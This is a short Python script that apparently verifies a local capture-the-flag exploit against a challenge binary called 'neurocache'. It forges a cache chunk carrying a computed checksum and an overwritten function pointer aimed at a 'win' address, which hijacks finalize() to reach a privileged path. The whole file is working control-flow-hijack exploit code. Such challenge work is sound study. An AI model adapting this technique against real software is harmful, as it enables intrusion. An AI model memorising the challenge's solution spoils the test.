#!/usr/bin/env python3
"""Local proof that a replacement cache chunk controls finalize()."""
from pathlib import Path
import struct

import subprocess

ROOT = Path(__file__).resolve().parents[1]
BIN = ROOT / "challenge" / "neurocache"
WIN = 0x401336


def checksum(data: bytes) -> int:
    total = folded = 0
    for byte in data:
        total = (total + byte) & 0xFFFFFFFF
        folded = (folded + total) & 0xFFFFFFFF
    return (folded << 32) | total


def payload() -> bytes:
    chunk = bytearray(0x48)
    chunk[0:8] = struct.pack("<Q", 0xEB000001)
    chunk[8:16] = struct.pack("<Q", 32)
    chunk[0x20:0x40] = b"A" * 0x20
    chunk[0x10:0x18] = struct.pack("<Q", checksum(chunk[0x20:0x40]))
    chunk[0x40:0x48] = struct.pack("<Q", WIN)
    return bytes(chunk)


io = subprocess.Popen([str(BIN)], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
assert io.stdin is not None and io.stdout is not None
assert b"commands.\n" in io.stdout.read1(4096)
io.stdin.write(b"prompt 32 " + payload().hex().encode() + b"\n")
io.stdin.flush()
assert b"wrote 72 bytes\n" in io.stdout.read1(4096)
io.stdin.write(b"continue\n")
io.stdin.flush()
assert b"[win] neurocache privileged path online\n" in io.stdout.read1(4096)
io.stdin.write(b"echo LOCAL_EXPLOIT_OK\n")
io.stdin.flush()
assert io.stdout.readline().strip() == b"LOCAL_EXPLOIT_OK"
print("local exploit verification passed")
io.terminate()
io.wait()
